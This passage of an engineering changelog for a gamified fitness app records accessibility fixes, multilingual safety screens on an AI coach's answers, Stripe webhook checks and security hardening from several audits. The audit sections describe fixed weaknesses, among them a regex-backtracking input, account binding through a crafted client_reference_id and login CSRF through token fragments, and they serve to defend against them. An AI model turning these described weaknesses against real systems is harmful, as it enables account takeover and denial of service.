form, plus Forgot password and Delete account signed out. Writes, coach-g,
the meal-photo upload and other players are answered by page routes (see
`scripts/measure/README.md`); the profile read is changed in memory to reach
the Premium and admin variants. Before the fixes (28b9ca0): 197 nodes on 55 of
the 100 views by theme (button-name 82, color-contrast 53,
page-has-heading-one 20, select-name 16, heading-order 14, label 6,
scrollable-region-focusable 6); the original 14 views were still at 0. After
(be0603f): 0 on all 102 (the meal-type picker joined the scan with its fix).
Raw results: the chapter folder's
`_build/chapter_inputs/raw/axe_release_candidate/` (`before_fixes/` holds the
first run, `run_notes.json` the method).

Things to keep:

1. **Series colours are the chart tokens.** Macros (protein, carbs, fat) and
   the Avatar Coach stats use `--chart-5`, `--chart-2`, `--chart-1`,
   `--chart-4`, which `src/index.css` sets per theme. The dark theme's
   literals (`#E5614A`, `#7FBBD4`, `#F59E0B`, `#5FBF7C`) were 2.1 to 3.4:1 as
   text on white. `--chart-5` in dark is 4.3:1 on `--gf-bg-elevated`: keep it
   off that ground as text (the Add Meal inputs use ink and a coloured edge).
2. **Gold fills take `--gf-on-accent`, error fills `--gf-on-error`.** White
   on gold was 1.9:1 (Premium billing toggle, admin refresh button,
   Marketplace badge). The `--gf-green` / `--gf-purple` aliases are gone from
   the files touched here.
3. **Onboarding paints charcoal in both themes**, so it keeps literal
   colours (like the workout-complete screen): `#F4B044` for the BMI label,
   `#A1A1AA` for "Continue without connecting". Its h1 is visually hidden;
   the step titles are h2. The age, weight and height pickers are spin
   buttons (`role="spinbutton"`, arrows, Page, Home, End); before, a keyboard
   could not reach them at all. The padding above the first value is a snap
   point: without it, mandatory snapping moved the minimum (16 yrs, 30 kg,
   120 cm) on to the next value, so it could never be chosen.
4. **Dialog titles are h2** (Add Meal, the meal estimate, the Premium sheet),
   with `role="dialog"` and `aria-modal`. Section titles under a screen's
   header are h2 (meal-plan card, Today's Log, Monthly Summary, Premium).
5. **Avatar Coach's send button referenced `conversation`, which does not
   exist**: typing one character threw a ReferenceError. Removed.
6. **`ActionSheet` stops clicks from bubbling.** Opened inside Add Meal, its
   option click reached Add Meal's backdrop through the React tree, so
   picking a meal type closed Add Meal too (confirmed on the old file). Its
   chosen option is `--gf-gold-text`, it is a named dialog, and a
   `SelectTrigger` is named "label: value".

`tests/release-candidate.spec.js` (Chromium, stubbed backend) covers 3, 5, 6
and the Premium limits.

**Copy: Premium has limits.** coach-g caps Premium at 100 text requests and
30 meal photos a Dubai day; the Premium page, its sheet, `RouteMeta`, the
Terms (now dated 29 November 2026), the generated `llms.txt` and the
free-cap refusal said "unlimited". All now read from `src/lib/premiumLimits.js`,
and `tests/unit/premium-limits.test.mjs` pins those figures to coach-g's
constants and fails if a no-limit claim returns. The welcome email already
had the limits (Phase 20). The free-cap refusal changed wording only, so the
hardened coach recording was re-made (`HARDENED_COMMIT`), and difference 0
in `coach-prompt.test.ts` names that one exception.

Left as they are, on purpose: `docs/SECURITY_AUDIT_2026-08-25.md` (a record of
the finding that led to the cap) and the support address
`support@gamefit.online` (owner decision). Not this repository: the
marketing site's `src/pages/llms.txt.ts` in `D:\gamefit-web` still says
"Unlimited AI".

Other Premium copy claims a reviewer may question, not changed here (owner's
call on what Premium sells): the sheet marks "Advanced workout plans" and
"Nutrition AI guidance" as Premium only, while free accounts can generate
plans and one-day meal plans within their 10 a month; the Premium page lists
"Global Leaderboard", "Advanced Analytics" and "Exclusive Avatar Items",
which no code gates, and a PRO badge "on your profile and leaderboard" that
only the profile shows.

## Phase 22: interface polish after the d1de16b capture (branch `fix/ui-polish-d1de16b`, 2026-11-29; merged to `main` in `e29820c`, #18)

Defects found while capturing screenshots of the release `d1de16b` for the
book chapter (the chapter folder's
`_build/figures/screens_d1de16b/screens_manifest.md`, "Interface defects").
Front end only: nothing under `supabase/` changed and there is no migration.
`tests/ui-polish.spec.js` (Chromium, stubbed backend) covers every item; 7 of
its 8 tests fail on `d1de16b`, and the eighth is the free-account control.

Things to keep:

1. **A sideways scroll row that holds sr-only text must be `relative`.**
   `sr-only` is `position: absolute`, and an overflow box clips an absolute
   descendant only when it is that descendant's containing block. The Avatar
   rank path's hidden ", locked" (Phase 19) escaped the row's clip: the Elite
   card's copy ended at x=436, and Chrome widened the layout viewport of a
   430 x 932 phone to 436 x 946 to fit it, so the fixed bottom nav ran 6 px
   off the right edge and 14 px off the bottom. In mobile emulation the
   symptom is `innerWidth` larger than the phone while `scrollWidth` equals
   `innerWidth`, so a check of `scrollWidth <= innerWidth` alone passes on the
   broken page; the spec checks `innerWidth` too. The Personal Records table
   box got the same class for its sr-only header.
2. **A fixed overlay must not be a child of a `space-y-*` container.**
   `space-y-5` gives every non-first child `margin-top`, and a `fixed
   inset-0` backdrop with a margin starts that far down, which left an
   undimmed 20 px strip above the meal-estimate and Add Meal sheets.
   `NutritionTab` now returns a fragment: the column, then the two sheets.
   Every other fixed overlay in the app measured `top 0` with no margin.
3. **The Coach "Premium Plans" are gone.** coach-g has no plan type
   for "Marathon Training", "Competition Prep" or "Advanced Powerlifting"
   (a plan request is days, duration, equipment and injuries, for every
   account), so there was nothing a Premium account could open. This branch
   first hid the three cards from Premium accounts; commit `2351a74` then
   removed them for every account, free accounts included.
4. **The Premium hero paints charcoal in both themes**, so its crown takes
   the gold fill `var(--gf-gold)`: 5.06:1 at worst (the lightest stop under
   the glow), against 3:1 for a graphic. It was `--gf-gold-text` on a violet
   gradient left over from before Ignition, 2.4 to 3.0:1 in the light
   theme. The hero sentence names only the five features listed below it.
5. **A coin figure always carries its unit**: `pluralize(n, 'coin')` where
   the number stands alone (Log Workout preview, Recent Activity), sr-only
   " coins" beside a coin icon (Marketplace, Kit Bag). Figures are grouped
   with `toLocaleString()`; `StatTile` does it for numbers.
6. **A rank is named with `getRank(level).display`** ("Beginner I") wherever
   it appears as a rank (Home, the Avatar hero). The tier name alone stays
   on the tier chip and the rank path, which are about tiers.
7. **The plan rating buttons share a row of their own**, equal widths, one
   line each (`flex-1` with `whitespace-nowrap` under `flex-wrap`): a screen
   too narrow for three moves a whole button down, never half a label.

Not changed (noted for the owner): the friends invite field's placeholder
`friend@example.com` equals the QA account's pending invite. (Profile's coin
figure, the balance earned minus spent, was labelled "All-Time Coins"; commit
`2351a74` renamed it "Coin Balance".)

**Accessibility.** `scripts/measure/axe-scan.cjs` (unchanged, axe-core
4.14.1, installed Chrome, QA account, dev server at `48cdec1`) found 0
violations on all 102 views by theme, including Avatar, Kit Bag, Log
Workout, the Premium page as a free account, the Nutrition tab with Add Meal
and with the meal estimate, and the dashboard. Nothing was blocked or
written. Raw results: the chapter folder's
`_build/chapter_inputs/raw/axe_ui_polish/` (`run_notes.json` has the
method). The Premium crown is `aria-hidden`, so axe does not see it; its
ratio above is computed from the colours.

## Phase 23: multilingual guards (branch `fix/multilingual-guards`, 2026-11-29; merged to `main` in `e29820c`, #18)

The held-out evaluation (PR #15, branch `eval/heldout-set`) found two known
gaps: an Arabic answer claiming a Premium upgrade and coins reached the user
unread, and a shoulder injury stated in Russian was not placed, so pulling
exercises were prescribed with no screen. Built **after** that measurement and
**without reading it**: the word lists come from the languages and the
existing table, not from the held-out cases. A held-out figure for these two
screens taken at this commit or later is no longer held out.

**Requests to the model are unchanged.** That is the design constraint, and
three tests hold it: `coach-prompt.test.ts` (fixture replay, untouched),
`eval/tests/fidelity.test.ts`, and `tests/unit/multilingual-guards.test.ts`,
which loads `d1de16b` from git objects and requires the same request-builder
output for 2,301 texts (90 of them non-English), the same screen results for
2,211 English texts, and the same first request bytes from both handlers on
five new Arabic and Russian scenarios. How it is kept:

- `injuryFor()` (the prompt) still reads English only. `screenedInjuryFor()`
  (the screen) also reads Arabic, Russian and Turkmen. A Russian injury note
  still gets the generic "could not place" prompt section; the screen now
  knows it is the shoulder. Wiring the multilingual reading into the prompt
  would change requests and need a re-recording; not done.
- A screen that now fires on an Arabic or Russian answer makes the one retry
  it always made, with the same English `correctionFor()` text.
- `coach-g` and `eval/lib/production.ts` call `guardContextFor(profile, body)`.
  An English context is the exact object it was (no `language` key).

What was added (`injury.ts`, `coach-guard.ts`):

- `foldText()`: tashkeel and tatweel removed; alef, yaa, taa marbuta, hamza on
  waw/yaa unified; Arabic-Indic and Persian digits to 0-9; ё to е. Identity on
  Latin text, which is why English behaviour cannot move.
- Word lists in a small notation (`*` = rest of the word, space = spaces);
  Arabic entries get the attached و ف ب ل ك / article in front and accusative,
  dual, plural and pronoun endings behind. Eight regions with names and
  diagnoses in Russian, Arabic and Turkmen; injury and acute words; Arabic and
  Russian exercise names for every movement pattern of the table; Arabic and
  Russian "left out" wording, avoid headings and "instead of" columns.
- Reward claims in Arabic and Russian: prize words, grant verbs (first person,
  passive, "you received"), streak/level/rank restored, "+500", deposits to the
  account, "you are now Premium", gift or free. Never a claim: a question, a
  refusal, an explanation of how the app awards these.
- Calorie floor: the digits and the unit words سعرة/سعرات, ккал/калорий
  (and калории, калория, килокалорий). The words for "a day" stayed English, so
  "Ешьте 800 ккал в день" still passed; `coach-hardening.test.ts` item 16
  pinned exactly that. (Phase 24 reads the Arabic and Russian day, total and
  meal words too, and the pin now expects a finding.)
- `FIXED_TEXTS.ar/.ru` (reward note, low intake, under 18, low BMI) and the
  Arabic and Russian injury reply, chosen by `fixedTextLanguage()` from the
  script of the user's own words (plan injury note, meal-plan allergies, chat
  turns newest first; never a coach turn, never the profile). Persian/Urdu
  letters or non-Russian Cyrillic letters mean English.

Things to keep:

1. **The closing lines stay English** (disclaimer, under-18 and injury
   sentences). They are on every answer, and the tagged answer comes back as
   history, so localising them would change every later request of every
   Arabic or Russian conversation.
2. **No `\p{L}` in the lists.** With `iu` it took 2.4 s to compile on the first
   answer of an isolate; `INTL_LETTER` (explicit Latin, Cyrillic and Arabic
   ranges) takes about 0.15 s, paid only by the first Arabic or Russian
   answer. The Arabic/Russian matchers run only where `INTL_SCRIPT` finds an
   Arabic or Cyrillic letter.
3. **In a list, the first entry that matches wins**, so a longer name comes
   before the shorter one it contains ("становая тяга" before "становая").
4. The lists mirror the English table and nothing more: rows and lat
   pulldowns to the chest are not excluded for a shoulder in any language.

Not done, on purpose or for the owner: the under-18 and low-BMI screens are
still English (the calorie floor's day wording was added in Phase 24); Turkmen
exercise names are not screened; the Russian and Arabic texts and lists have not been reviewed by
a native speaker (the owner reads Russian and Turkmen); no paid run.

## Phase 24: final-audit fixes (1 December 2026)

Branch `fix/final-audit-2026-12-01`, cut from `main` at `1ed6928`, opened as a
pull request and not merged. The final code audit (the chapter folder's
`_build/audit_2026-12-01/code_audit_final.md`) found four MAJOR and twenty
MINOR items. This branch fixes the code-only ones; `code_fixes_final.md`
beside the audit lists every item with its commit and the check results. No
migration was added or edited, and nothing was run against the hosted project,
the deployed site or the Anthropic API. New tests are in
`tests/unit/final-audit.test.ts`, with the injury corpus in
`tests/unit/injury-corpus.ts`.

What changed, and why:

- F1, the Arabic and Russian injury reading (`injury.ts`). Generic words made
  ordinary chat read as an injury: Russian "проблема" and
  "восстанавливаться", Arabic "مشكلة", "تعافى", and "عملية", "قطع", "كسر"
  (also "process", "pieces", "to break"). They are gone from the injury and
  acute lists; the last three count only next to a body region ("كسر في
  الرسغ"). Legs and arms (Russian "ноги", "руки"), the thigh ("бедро",
  "فخذ"), the Arabic leg "ساق", the pelvis "حوض" and the back "ظهر" are now
  weak names: they count in the plan form, and in chat only next to an injury
  word, at most two small words apart. The back needs the article or a
  pronoun and never counts after a word that makes it noon ("بعد الظهر"), and
  a cut of meat is not a thigh ("فخذ الدجاج"). A corpus of 137 ordinary
  Arabic and Russian messages, every audit probe included, gave 17 injuries
  before and 0 after; 24 real injury sentences are still placed.
- F1, "no injuries" in the plan form. `NOTHING` now takes the natural
  phrasings in English, Russian, Arabic and Turkmen ("I have no injuries",
  "нет травм", "لا توجد إصابات", "şikes ýok"). It is shared by the prompt's
  reading and the screen's, so for these notes the request the model is sent
  changes: the cautious "could not place" section is no longer in it. A test
  in `multilingual-guards.test.ts` names this as the one intended difference
  from `d1de16b`; every recorded text still builds the same request.
- F2, the calorie floor (`coach-guard.ts`). It now reads the Arabic and
  Russian words for a day, a total, a target and the meals of a meal plan,
  and, so that a deficit, a burn, a refusal or a warning is not read as advice
  to eat that little, those words too. A space-grouped Russian figure ("1 800
  ккал") is read as one number. The two assertions that pinned "Ешьте 800 ккал
  в день." and its Arabic twin as passing now expect a finding.
- n9, the reward screen: future explanations ("вам будут начислены монеты")
  are not claims; "Вы стали Premium." and "أصبحت الآن مشتركا في بريميوم." are.
- F3, `npm audit fix`, lockfile only: glob, cross-spawn, react-router and
  react-router-dom, set-cookie-parser. `npm audit` reports 0, and
  `@capacitor/cli` stays pinned.
- F4 item 4: the meal runner checks every locked dish's calorie label against
  `eval/meal/sample.lock.json` and stops before any model call on a mismatch.
- n8: `scripts/measure/README.md` says the first-load figure changes with the
  `VITE_` build values, and that the chapter's 778,415 raw and 241,821 gzip
  bytes are from a build with none.
- n10: a meal photo whose analysis failed is removed from the bucket (best
  effort), and the `mealPhoto.js` comment names test files that exist.
- n11: meal number fields are trimmed before the blank check (calories of
  spaces alone were saved as 0 kcal), and Arabic-Indic, Persian and full-width
  digits are read through `toAsciiDigits()` in `otp.js`.
- n12: the sign-up code field has no `maxLength`, which cut a pasted "1234
  5678" to seven digits.
- n16: the root error boundary passes `captureError`, which reports to Sentry
  only when a DSN is set.
- n19: Avatar Coach's quick prompts no longer ask about the four stats, which
  the request never carries (the smaller change than sending them).
- n15: Premium's marketplace rewards line says "(coming soon)", on the page and
  in the sheet.
- The open item on the request size: `coach-g` refuses a body over 256 KB with
  413 before parsing it (`_shared/request-body.ts`), and the app now sends
  only the last 20 chat turns, which is all the server ever read.
- n18: the stale "not merged" headings above, Phase 22 item 3, and two
  statements in `eval/README.md`.

Things to keep:

1. In chat a weak region name needs an injury word next to it (`near()` in
   `injury.ts`). Adding a word with a common second meaning to a region's
   `names` instead of its `weak` list brings the false positives back; run the
   corpus test.
2. The Arabic and Russian calorie lists hold no Latin word and run only on
   text with an Arabic or Cyrillic letter, so English is read exactly as at
   `d1de16b` (the comparison test still passes). Keep both properties.
3. `NOTHING` feeds the system prompt. A change there changes requests; extend
   the intended-difference test when you change it.
4. `COACH_HISTORY_WINDOW` in `src/lib/coach.js` must equal `HISTORY_WINDOW`
   in `history-tag.ts` (a test pins it), and the 256 KB limit assumes the app
   sends no more than that window.
5. The first-load figure depends on the build values and the lockfile. With
   no `VITE_` values it was 778,415 raw and 241,821 gzip at `1ed6928`,
   779,829 and 242,329 after the audit fix, and 779,907 and 242,357 at the
   head of this branch.

Not done here: n13 (the Stripe checks need a change to `apply_stripe_event`;
the SQL is in `code_fixes_final.md`; done in Phase 25), the admin sample-data page, the iOS
`Package.swift` (needs a Mac), the license, tags and a deposit for the
evaluation runs (F4 items 1 to 3, owner's decisions), n14 (keep-alive, an
operations check), and n17 (informational). The meal number inputs are still
`type="number"`, so a browser hands Arabic-Indic digits to the schema only
where it converts them itself. An analyzed meal photo still stores a 7-day
signed URL (m17). Sentry still has no `beforeSend`. The Arabic and Russian
lists have not been reviewed by a native speaker or measured on real answers.

## Phase 25: Stripe event checks (1 December 2026)

Branch `fix/stripe-event-checks`, cut from `main` at `644c75e`, opened as a
pull request and not merged. It closes audit item n13 with one migration,
`20261201120001_stripe_event_checks.sql`, which replaces the six-parameter
`apply_stripe_event` with a seven-parameter one. Nothing was run against the
hosted project or Stripe.

**Release order (owner steps):** apply the migration first (a dry run must
list only this file), then merge, which redeploys `stripe-webhook`. The
deployed function calls with six named parameters; the seventh,
`p_payment_status`, defaults to null, and null grants as before, so that call
keeps working. Deployed the other way round, every event answers 500 until
the migration is applied (Stripe retries for up to three days).

What changed:

1. `checkout.session.completed` grants only for `paid` and
   `no_payment_required`. Any other status (`unpaid`: a delayed payment
   method) binds the Stripe customer and subscription, grants nothing, and is
   recorded as the new outcome `pending`, so no welcome email goes out. The
   `invoice.paid` that follows the payment grants.
2. `invoice.paid` is recorded as `ignored` (answered 200) when the profile has
   a subscription and the invoice names another. An invoice that names no
   subscription is applied as before. A renewal that heals a profile without
   a subscription now binds the invoice's subscription.
3. `stripe_webhook_events` gained `stripe_subscription_id` (null unless the
   row is bound to a profile), and an `invoice.paid` is stale when an applied
   deletion of the same subscription is at or after it, so a deletion and a
   renewal of the same second end Premium in either arrival order.
4. `stripe-event.ts` passes `p_payment_status`, and reads an invoice's
   subscription from `parent.subscription_details.subscription` when the
   top-level field is absent (Stripe API 2025-03-31 moved it; which version
   the live endpoint uses is not recorded here).

Things to keep: a null payment status must keep granting, because it is what
the old deployment sends during the release window; and only `applied` rows
order the stream, so `pending` and `ignored` never move the newest time.
Seven new tests in `tests/unit/stripe-webhook.test.ts`; each of the three
checks was reverted once to confirm its test fails without it.

Known limits, not fixed here: a subscriber who pays by a delayed method gets no
welcome email (it is sent only for an applied checkout); if the
`invoice.paid` of a delayed payment is delivered before its unpaid checkout,
it finds no profile and the checkout then waits for a payment already recorded
(handling `checkout.session.async_payment_succeeded` would close this, and
needs the endpoint subscribed to it in Stripe); an `invoice.paid` of a deleted
subscription from a later second still re-grants; and `create-checkout`
creates a new Stripe customer for every checkout and does not refuse a Premium
account, so a second subscription moves the profile to the new customer and
the first one's events then find no profile. (The refusal was added in Phase
26.)

## Phase 26: security audit run 3 hardening (1 December 2026)

Run 3 of the security audit (four source-only hunters on 1ed6928 and 709305e,
records in `C:/Users/ASUS/security-audit-skill/gamefit-app/run-3/`) confirmed
no finding. This phase fixes its hardening notes that need no migration:

- **Body caps on the functions without a Supabase JWT.** `stripe-webhook` read
  `req.text()` and `strava-auth` read `req.json()` before any check, from any
  caller. Both now read through `_shared/request-body.ts`: `readTextBody`
  (1 MB, decodes exactly as `req.text()` does, so Stripe signatures still
  match) and `readJsonBody` with `MAX_SMALL_BODY_BYTES` (16 KB).
  `create-checkout` uses the small cap too.
- **No empty webhook secret.** `stripe-webhook` answers 500 when
  `STRIPE_WEBHOOK_SECRET` is unset, before reading the body; it used to pass
  `''` to the library. Stripe retries a 500 for three days.
- **Checkout binding needs both ids.** `stripeEventParams` binds an account
  only from `metadata.user_id`, and only when `client_reference_id`, if set,
  names the same account. `create-checkout` sets both. A dashboard Payment
  Link or pricing table opened with `?client_reference_id=<someone's id>` has
  no per-session metadata, so it binds nobody.
- **One live subscription per account.** `create-checkout` answers 409 when
  the account's stored Stripe customer, or any customer with its email, has a
  subscription that is active, trialing, past_due or incomplete. `unpaid` does
  not block: Stripe has stopped retrying it, and with no billing portal it
  would lock a lapsed payer out for good. Every session gets a customer (the
  stored one, else one with the account's email, else a new one created with
  idempotency key `gamefit-customer-<user id>`), and that customer's other
  open Checkout sessions are expired first, so two tabs cannot both be paid;
  if expiring fails it answers 503 and creates nothing. If the profile cannot
  be read it answers 503 and starts nothing (changed in phase 27; it used to
  proceed).
- **No tokens in monitoring or analytics.** The web client uses the implicit
  flow, so after a sign-in the URL fragment holds session tokens.
  `src/lib/scrub-url.js` strips the query and fragment from every URL Sentry
  (`beforeSend`, `beforeSendTransaction`, `beforeBreadcrumb`) and PostHog
  (`before_send`) would send, and drops Sentry console breadcrumbs. Both SDKs
  are still inert until their keys are set.
- **CI.** `e2e-signed-in` now `needs: verify` (so the item-15 guard runs
  first) and checks out with `persist-credentials: false`.
- **Regex backtracking in the "no injuries" reading (a real regression of
  Phase 24).** `NOTHING_ITEMS_EN` had `injur\w+` and a separator that could be
  glued to it, so a plan note like `no injury` + `orinjury` x 36 split in
  exponentially many ways: measured 44 ms at 122 characters and 11.5 s at 186,
  and the cap is 300. The items are now whole words (`injur(?:y|ies)`) and
  `or`/`and` need spaces around them; the worst 300-character note in any of
  the four languages now takes about 11 ms. A timing test pins it.
- **Meal photo refused by the provider.** A 400 or 413 after the schema retry
  (the caller's own bytes) is refunded only within the daily meal-refund bound
  (`consume_meal_refund`, migration 20261129120001, confirmed applied in
  production on 1 December). A provider-side failure (429, 5xx) is still
  refunded without the bound.
- **Array free-text fields refused before the reservation.** `injuries`,
  `allergies`, or a chat turn's `content` that is an array gets 400 before any
  credit is reserved: `String()` of a deeply nested array overflows the stack,
  some of it after the paid call, where the outer catch refunded it. Numbers
  and flat objects are converted as before (the recorded scenarios pin that).
- **Account deletion no longer leaves a paying subscription behind.**
  `delete-account` used to log a failed Stripe cancel and delete anyway; the
  profile held the only copy of the subscription id, so the former user kept
  being billed. `_shared/stripe-cancel.ts` (`endSubscription`) now deletes only
  when the cancel succeeded, the subscription had already ended, or Stripe does
  not know the id; otherwise the function answers 502 with a retry message and
  deletes nothing.

Deferred by the run's coverage critic (not fixed): `coach-g` calls
`verifyPremium`, a live Stripe lookup, on every request with no per-user rate
limit, and `verifyPremium` treats a Stripe 429 as "not Premium", so one account
flooding Stripe's shared read limit could make other Premium users fail the
gate. A short per-isolate cache of positive results would close it.

Tests: `tests/unit/audit-run3.test.ts`; the webhook fixture now carries both
ids, as real checkouts do.

Still open, owner or later work: the native sign-in redirect record from
run 2 (custom URL scheme; depends on the hosted redirect list and matters
only once the native apps ship, the fix is verified App Links), a checkout
completed after its account was deleted is not cancelled, the hosted
"Secure password change" and "Confirm email" settings should be checked, and
failed-run Playwright reports from before 520dea2 may hold QA credentials
until about 12 December 2026 (delete them and change the QA password if the
E2E secrets were set then).

## Phase 27: review and audit fixes (merged to `main` as `6ff9835` and deployed, 10 December 2026)

Seven findings from the chapter-revision code review plus a four-part audit
(database, Edge Functions, frontend and config, app logic) of `b961c4f`.
Code-only fixes are in this branch; the database findings need migrations and
were held for the owner's decision (listed at the end).

- **Re-authentication.** `_shared/reauth.ts`: second factors (`totp`,
  `mfa/*`) never count as a recent sign-in; a held session could enroll TOTP
  with no password and delete the account. `/reset-password` opens its form
  only for a session whose `amr` has a `recovery` entry from the last 30
  minutes (`isRecentRecoverySession` in `src/lib/reauth.js`); the server half
  is the hosted "Secure password change" setting. Google re-auth asks for the
  account chooser (`prompt: 'select_account'`); Google offers no forced
  password prompt.
- **Login CSRF.** `src/api/session-url-guard.js` is the web client's
  `detectSessionInUrl`. A URL fragment with tokens is accepted only if it does
  not replace a different stored user, an email link lands on its own path
  (recovery on `/reset-password`, others on `/login`), and a Google return
  (`/dashboard`, `/profile`) finds the marker `signInWithGoogle` sets in
  sessionStorage. Refused fragments are wiped from the address bar. Residual:
  a signed-out browser can still be signed in by a crafted confirmation link;
  closing it needs `token_hash` email templates (owner, dashboard).
- **Progression.** Targets need a recorded age >= 18 and BMI >= 18.5
  (`recordedAdultWithHealthyBmi`); standard sets per session are capped by
  level (16/20/22), which changes none of the six evaluation profiles; the
  plan reader ignores RPE scale ranges, warm-up lines' effort, and list lines
  with a set count but no reps or time; the one retry keeps a safety-clean
  first plan unless the retry is clean and misses fewer targets (new action
  `first_answer_kept`); a throwing retry is a failed retry; each Anthropic
  call times out after 60 s so the refund path runs. Replaying the 198 logged
  answers of the 10 December adaptability run: no reader decision changed in
  264 checks; the retry rule would have kept the first plan in 3 of 11
  retries.
- **Edge Functions.** `create-checkout` (above; price filter licensed +
  interval_count 1); `delete-account` reads the profile with an error check
  (503 before any change), caps the body, and removes nested photo folders;
  `strava-auth` fetches time out after 15 s.
- **App.** Completion screen uses its own save result; the workout timer runs
  on the wall clock; badges come from `user.badges` and the total from an
  exact count; Profile awaits its save and fills the form from the loaded
  user; premium is polled after checkout; pull-to-refresh reloads; level 10
  shows a full ring; PostHog `disable_capture_url_hashes` and
  `disable_session_recording`; Android `allowBackup="false"`.

- **Independent review follow-ups (same merge).** The reset page measures the
  recovery age on the token's own `iat`, so a phone with a slow clock still
  opens a fresh link; signed in without a reset link it says so instead of
  "invalid link". The resent confirmation email passes `emailRedirectTo`
  `/login?verified=1`, because the guard accepts a confirmation only on
  `/login`. "RPE 7/10" reads as 7. After a save the workout total is counted
  again rather than +1 (a refresh during the save may already include it), and
  a load still in flight at logout cannot put the old account back
  (`sessionGeneration`).
- **Deploy check.** Vercel succeeded; the Supabase integration redeployed only
  the functions whose source changed (`coach-g` 49, `create-checkout` 44,
  `delete-account` 9, `strava-auth` 43; `stripe-webhook` stayed at 46), and all
  18 downloaded files matched `main`.
- **Testing notes.** A new worktree has no `.env.local` (gitignored): copy it
  from the main checkout before `npm run test:e2e`, or every page renders blank
  and most tests fail on a missing `h1`. After a Playwright upgrade run
  `npx playwright install chromium webkit`; the first run here failed 122 tests
  on a missing browser executable. Against production on WebKit, the real
  Turnstile widget logs "Blocked a frame with origin challenges.cloudflare.com"
  as a page error on `/login`, `/register` and `/forgot-password`; it is
  Cloudflare's, and local runs (test site key) do not show it.
- **Signed-out visitors are sent to sign in (fixed 11 December 2026, branch
  `fix/protected-routes`).** The signed-in screens (`/onboarding`,
  `/dashboard`, `/train`, `/coach`, `/leaderboard`, `/marketplace`, `/avatar`,
  `/profile`, `/monthly-summary`, `/avatar-coach`) sit inside the layout route
  `src/components/RequireSession.jsx`, which redirects to `/login` with the
  page in router state; `/login` returns there after a password sign-in
  (`safeReturnPath` in `src/lib/returnPath.js`: same-app paths only, never a
  sign-in page). Two choices not to undo: the guard reads the stored session
  (`getSession`), not `getUser`/`getMe`, because `getUser` answers "no user"
  when the network fails and an offline phone would be signed out; and a
  deliberate sign-out is not remembered as a return page. `/premium`, the
  legal pages and `/strava/callback` stay public. The leaderboard-control
  tests in `tests/friends.spec.js` used to open the page signed out; they now
  plant a stub session in storage (an `addInitScript` over
  `Storage.prototype.getItem`), which works in WebKit where routing does not.

Held for the owner (each needs a product decision): a Stripe billing portal
(no way to cancel today); Premium shown from the server's live check rather
than `account_type`; streak calendar in Dubai days; CSP pinned to the
project's Supabase origin with a report endpoint, and a meta CSP for the
native shells; Stripe live keys before public traffic. All of these were
done in Phase 28 except the Stripe live keys.

### The five migrations of 11 December 2026 (applied, merge `4592baf`)

The database items that were held are five migrations, drafted on branch
`feat/held-migrations-2026-12-11` and applied to production on 11 December
2026 after the owner approved them and the read-only check below passed
(c1 to c8 all 0, c9 and c10 true, only these five pending, no meal photos
stored yet). Read back from production afterwards: the photo-count function
is owned by `postgres` (bypasses RLS) and answers true for a signed-in user;
the upload policy calls it; `log_pr` is closed to anon; `consume_strava_call`
is service-role only; `friend_blocks` has RLS and no client grants; all seven
size constraints and three triggers exist; `strava-auth` went to v44 and its
live source matches the repo; CI on `4592baf` passed in every job, including
the signed-in tests. `npx supabase db query --linked` runs read-only
SQL through the Management API with the CLI login (copy `supabase/.temp` from
the main checkout into a worktree first).

- `20261211120001_quotas.sql`: profile text columns at most 100 characters,
  `avatar_config` 8192 bytes, `connected_apps` 20 entries; `meal_logs` 100 and
  `coach_feedback` 200 inserts per Dubai day (advisory lock per user and table;
  a client `created_at` is replaced with the insert time); meal photos exactly
  `<uid>/<file>`, 60 a day and 2000 in total. The photo cap counts files, not
  bytes, and has no lock, so simultaneous uploads can overshoot slightly.
- `20261211120002_friend_blocks.sql`: declining blocks the inviter (later
  invites become dead letters, same answer as an unknown address); inviting
  someone you blocked lifts your block; `respond_to_friend_invite` locks both
  profiles in uuid order before invite rows, the order `invite_friend` uses.
- `20261211120003_log_pr_lock_and_grants.sql`: profile lock before the
  20-a-day count; EXECUTE revoked from public and anon.
- `20261211120004_strava_throttle.sql` plus `strava-auth`: 10 Strava calls per
  user per 15 minutes, 429 over the limit, fails closed if the check errors.
  Merge both together (one push): the function refuses to call Strava without
  the table. Strava is `comingSoon` in onboarding, so no user reaches it yet.
- `20261211120005_revoke_table_extras.sql`: TRUNCATE, REFERENCES and TRIGGER
  revoked from client roles on every public table. Default privileges are
  unchanged, so a future table's migration must revoke them itself.

The check that gated it is in the header of the quotas migration; c9 or c10
false would have meant every photo upload failed. Tests: 39 PGlite
tests in `tests/unit/held-migrations-2026-12-11.test.mjs` (34 fail with the
migrations removed), the authorization matrix at 260 cases (was 234). PGlite
is one connection, so the race fixes are checked by where the lock sits, not
by reproducing the race. The book chapter's Table 5 reports the dated
1 December run (81 and 69 cases) and stays true after this lands.

## Phase 28: product items of 11 December 2026 (merged to `main` as `1a7f8bf`, `4566412`, `dc630e6` and `6c53fae`)

These close the items Phase 27 held for the owner, except the Stripe live
keys, and the remaining findings of the app audit of 10 December. CI passed
in every job on `1a7f8bf` and `4566412`.

### CSP pinned, reported, and in the native shells (`1a7f8bf`)

`vercel.json` is the only place the content security policy is written.
`scripts/csp-policy.mjs` reads it for the Vite plugin, the end-to-end header
server and the tests. Supabase is pinned to
`https://bigqoiekozxfgiznoedm.supabase.co` in img-src and connect-src. There
is no wildcard and no `wss:`, because the app uses no realtime; if realtime is
ever added, add that one project's `wss://` origin. Every build fails when
`VITE_SUPABASE_URL` is a different project, so change `vercel.json` and
`SUPABASE_ORIGIN` together. Violations go to the Edge Function `csp-report`
through report-uri, report-to and a `Reporting-Endpoints` header. It runs
with `verify_jwt = false`, stores nothing, logs one redacted line per
violation and answers 204. A new route word must be added to
`KNOWN_PATH_SEGMENTS`, or its unit test fails.

The apps must be built with `npm run build:native`, never a plain
`npm run build`. That command writes the same policy into `index.html` as a
meta element, minus frame-ancestors, report-uri, report-to and sandbox. Keep
`<head>` literal, with no attributes, in `index.html`: Capacitor Android
inserts its inline bridge script right after it, and the meta element must
come after the bridge, or Android blocks it. `tests/csp.spec.js` serves the
production build with every `vercel.json` header from a second Playwright
server on E2E_PORT + 10; it swaps the report URL for a local sink and skips
against deployed URLs. When the PostHog key is set, allow its assets host in
script-src or disable its external script loading.

Checked live after the merge: the header is served with `X-Vercel-Cache:
MISS`, a POST to `csp-report` answers 204, and `/`, `/login`, `/register` and
`/privacy` raise no violation at phone and desktop sizes. An image from
another Supabase project was blocked and reported, as intended. In the in-app
browser pane the service worker does not register ("unknown error when
